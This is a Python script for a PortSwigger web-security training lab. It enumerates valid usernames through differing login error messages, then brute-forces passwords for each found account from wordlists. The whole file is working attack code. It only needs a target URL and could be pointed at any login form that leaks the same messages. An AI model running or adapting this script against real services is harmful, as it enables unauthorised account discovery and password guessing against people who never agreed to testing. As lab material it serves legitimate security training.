# 8 jan 2026
#
# Script used in the following authentication vulnerability lab:
# https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses
# 
# Usernames from "https://portswigger.net/web-security/authentication/auth-lab-usernames"
# Passwords from "https://portswigger.net/web-security/authentication/auth-lab-passwords"

import requests

LAB_SESSION = "[WEIRD_NUMBER_AND_LETTER_STRING_IN_URL_COMES_HERE]"
URL = f"https://{LAB_SESSION}.web-security-academy.net/login"
HEADERS = {
    "Host": f"{LAB_SESSION}.web-security-academy.net",
    "Referer": f"https://{LAB_SESSION}.web-security-academy.net/login"
}

def main():
    username_list = get_all_lines("1-usernames.txt")
    valid_usernames = test_username_list(username_list, True)
    password_list = get_all_lines("1-passwords.txt")
    password = {}
    for username in valid_usernames:
        password[f"{username}"] = test_password_list(username, password_list, True)
    print("\n\n")
    print(password)

def test_password_list(username: str, password_list: list, show: bool) -> str:
    password_list_len = len(password_list)
    if show:
        print(f"--- Starting to try finding password for username '{username}' ---")
    for index, password in enumerate(password_list):
        if try_login(username, password):
            if show:
                print("-" * 44)
                print()
                print(f"({index+1}/{password_list_len}) - Password to '{username}' is: {password}")
                return password
        else:
            if show:
                print(f"({index+1}/{password_list_len}) - '{password}' is invalid.")
    if show:
        print()
        print("Correct password not found.")
        print()
        print("-" * 44)

def test_username_list(username_list: list, show: bool) -> list:
    username_list_len = len(username_list)
    valid_usernames = []
    if show:
        print("--- Starting to try finding valid usernames ---")
    for index, username in enumerate(username_list):
        if username_exists(username):
            if show:
                print(f"({index+1}/{username_list_len}) - '{username}' is valid!!!")
            valid_usernames.append(username)
        else:
            if show:
                print(f"({index+1}/{username_list_len}) - '{username}' is invalid.")
    if show:
        print("-" * 44)
        print()
        print("Valid usernames:")
        for username in valid_usernames:
            print(f"- {username}")
        print()

    return valid_usernames

def username_exists(username: str):
    data = {
        "username": username,
        "password": "password"
    }
    response = requests.post(URL, headers=HEADERS, data=data)
    return not "Invalid username" in response.text

def try_login(username: str, password: str):
    data = {
        "username": username,
        "password": password
    }
    response = requests.post(URL, headers=HEADERS, data=data)
    return not "Incorrect password" in response.text

def get_all_lines(txt_file: str):
    with open(txt_file, 'r') as file:
        return [line.strip() for line in file if line.strip()]

if __name__ == "__main__":
    main()